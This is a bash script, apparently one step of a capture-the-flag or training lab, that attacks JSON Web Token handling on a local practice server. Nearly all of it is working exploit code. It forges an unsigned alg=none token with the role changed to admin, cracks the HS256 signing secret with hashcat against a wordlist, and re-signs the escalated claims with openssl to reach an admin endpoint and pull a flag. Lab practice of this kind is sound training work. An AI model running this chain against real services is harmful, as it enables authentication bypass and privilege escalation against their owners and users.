#!/usr/bin/env bash
# 27 JWT from a Kali terminal: decode with base64, try alg=none, crack HS256 with hashcat -m 16500, re-sign with openssl.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
b64d() { local s=$(tr -- '-_' '+/' <<<"$1"); while (( ${#s} % 4 )); do s+="="; done; base64 -d <<<"$s"; }
b64u() { base64 -w0 | tr -- '+/' '-_' | tr -d '='; }
tok=$(curl -s -X POST $T/jwt/login | jq -r .token)
IFS=. read -r h p s <<<"$tok"; echo "[*] header $(b64d $h)  payload $(b64d $p)"
claims=$(b64d $p | jq -c '.role="admin"')
none="$(echo -n '{"alg":"none","typ":"JWT"}' | b64u).$(echo -n "$claims" | b64u)."
echo "[*] alg=none -> $(curl -s -H "Authorization: Bearer $none" $T/jwt/admin | head -c 100)"
echo "$tok" > /tmp/wk/jwt.txt
printf '%s\n' secret password 123456 jwt changeme admin letmein sunshine qwerty > /tmp/wk/jwtwords.txt   # use rockyou.txt in practice
hashcat -m 16500 -a 0 /tmp/wk/jwt.txt /tmp/wk/jwtwords.txt --force --quiet --potfile-disable > /tmp/wk/jwt.cracked 2>/dev/null || true
key=$(awk -F: '{print $NF}' /tmp/wk/jwt.cracked); echo "[*] hashcat: secret = $key"
np=$(echo -n "$claims" | b64u)
sig=$(echo -n "$h.$np" | openssl dgst -sha256 -hmac "$key" -binary | b64u)
curl -s -H "Authorization: Bearer $h.$np.$sig" $T/jwt/admin | tee /tmp/wk/w27; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w27 | head -1)"
